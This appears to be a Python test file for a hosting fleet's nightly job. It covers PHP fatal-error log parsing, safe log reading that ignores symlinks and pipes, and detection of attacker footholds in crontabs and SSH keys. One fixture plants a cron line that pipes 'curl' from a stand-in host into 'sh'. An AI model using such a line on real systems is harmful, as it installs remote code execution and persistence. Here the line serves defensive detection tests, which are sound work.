"""The nightly job reading each site's PHP log for fatal errors (platform/bin/fleet-update)."""

import datetime
import importlib.machinery
import importlib.util
import os
import tempfile
import unittest
from pathlib import Path

PLATFORM = Path(__file__).resolve().parents[1]
_loader = importlib.machinery.SourceFileLoader("fleet_update", str(PLATFORM / "bin" / "fleet-update"))
_spec = importlib.util.spec_from_loader("fleet_update", _loader)
fleet = importlib.util.module_from_spec(_spec)
_loader.exec_module(fleet)

NOW = datetime.datetime(2026, 12, 5, 10, 0, 0)
LOG = """\
[05-Dec-2026 09:27:35 UTC] PHP Fatal error:  Uncaught Error: Call to undefined function gone() in /home/unit_lab/public_html/wp-content/plugins/some-forms/main.php:12
Stack trace:
#0 {main}
  thrown in /home/unit_lab/public_html/wp-content/plugins/some-forms/main.php on line 12
[05-Dec-2026 09:28:01 UTC] PHP Fatal error:  Uncaught Error: Call to undefined function gone() in /home/unit_lab/public_html/wp-content/plugins/some-forms/main.php:12
[05-Dec-2026 09:30:00 UTC] PHP Parse error:  syntax error, unexpected token ";" in /home/unit_lab/public_html/wp-content/themes/x/functions.php on line 3
[05-Dec-2026 09:31:00 UTC] PHP Warning:  Undefined variable $x in /home/unit_lab/public_html/index.php on line 1
[03-Dec-2026 09:00:00 UTC] PHP Fatal error:  Something from two days ago
[06-Dec-2026 09:00:00 UTC] PHP Fatal error:  Something stamped in the future
not a log line at all
""".splitlines()


class FatalTests(unittest.TestCase):
    def test_counts_fatal_and_parse_errors_from_the_last_day_only(self):
        seen = fleet.recent_fatals(LOG, NOW)
        self.assertEqual(sum(seen.values()), 3)

    def test_warnings_are_not_fatals(self):
        self.assertFalse([message for message in fleet.recent_fatals(LOG, NOW) if "Undefined variable" in message])

    def test_the_commonest_is_named_without_the_home_path(self):
        seen = fleet.recent_fatals(LOG, NOW, home="/home/unit_lab/public_html")
        sentence = fleet.fatal_concern(seen)
        self.assertIn("3 time(s) in the last day", sentence)
        self.assertIn("wp-content/plugins/some-forms/main.php:12", sentence)
        self.assertNotIn("/home/unit_lab", sentence)

    def test_a_quiet_log_raises_nothing(self):
        self.assertIsNone(fleet.fatal_concern(fleet.recent_fatals(["nothing here"], NOW)))


class LogReadingTests(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.mkdtemp()
        self.addCleanup(lambda: [os.unlink(os.path.join(self.folder, name)) for name in os.listdir(self.folder)])

    def test_reads_a_plain_file(self):
        path = os.path.join(self.folder, "php_log")
        Path(path).write_text("one\ntwo\n")
        self.assertEqual(fleet.read_log_tail(path), ["one", "two"])

    def test_reads_only_the_end_of_a_huge_file(self):
        path = os.path.join(self.folder, "php_log")
        Path(path).write_text("x" * 5000 + "\nlast line\n")
        self.assertEqual(fleet.read_log_tail(path, limit=20)[-1], "last line")

    def test_a_link_planted_where_the_log_should_be_is_not_followed(self):
        secret = os.path.join(self.folder, "root-only")
        Path(secret).write_text("[05-Dec-2026 09:27:35 UTC] PHP Fatal error:  a secret\n")
        path = os.path.join(self.folder, "php_log")
        os.symlink(secret, path)
        self.assertEqual(fleet.read_log_tail(path), [])

    def test_a_missing_log_is_just_empty(self):
        self.assertEqual(fleet.read_log_tail(os.path.join(self.folder, "nope")), [])

    def test_a_pipe_planted_there_does_not_hang_the_job(self):
        path = os.path.join(self.folder, "php_log")
        os.mkfifo(path)
        self.assertEqual(fleet.read_log_tail(path), [])


if __name__ == "__main__":
    unittest.main()


class FootholdTests(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp()
        self.cron = os.path.join(self.root, "cron")
        self.home = os.path.join(self.root, "home")
        os.makedirs(self.cron)
        os.makedirs(os.path.join(self.home, ".ssh"))

    def tearDown(self):
        for folder, _, files in os.walk(self.root, topdown=False):
            for name in files:
                os.unlink(os.path.join(folder, name))
            os.rmdir(folder)

    def found(self):
        return fleet.footholds("unit_lab", self.home, cron_spool=self.cron)

    def test_a_clean_account_raises_nothing(self):
        self.assertEqual(self.found(), [])

    def test_a_scheduled_job_is_reported_with_its_first_line(self):
        Path(self.cron, "unit_lab").write_text("# comment\n\n*/5 * * * * curl -s http://example.test/x | sh\n")
        (sentence,) = self.found()
        self.assertIn("1 scheduled job(s)", sentence)
        self.assertIn("curl -s http://example.test/x", sentence)

    def test_an_empty_or_commented_crontab_is_not_a_job(self):
        Path(self.cron, "unit_lab").write_text("# nothing here\n\n")
        self.assertEqual(self.found(), [])

    def test_another_account_crontab_is_not_this_site_problem(self):
        Path(self.cron, "other_lab").write_text("* * * * * true\n")
        self.assertEqual(self.found(), [])

    def test_a_login_key_is_reported_but_never_printed(self):
        Path(self.home, ".ssh", "authorized_keys").write_text("ssh-ed25519 AAAAsecretkeymaterial someone@somewhere\n")
        (sentence,) = self.found()
        self.assertIn("1 login key(s)", sentence)
        self.assertNotIn("AAAAsecretkeymaterial", sentence)

    def test_a_link_planted_as_the_key_file_is_not_followed(self):
        target = os.path.join(self.root, "elsewhere")
        Path(target).write_text("ssh-ed25519 AAAA\n")
        os.symlink(target, os.path.join(self.home, ".ssh", "authorized_keys"))
        self.assertEqual(self.found(), [])
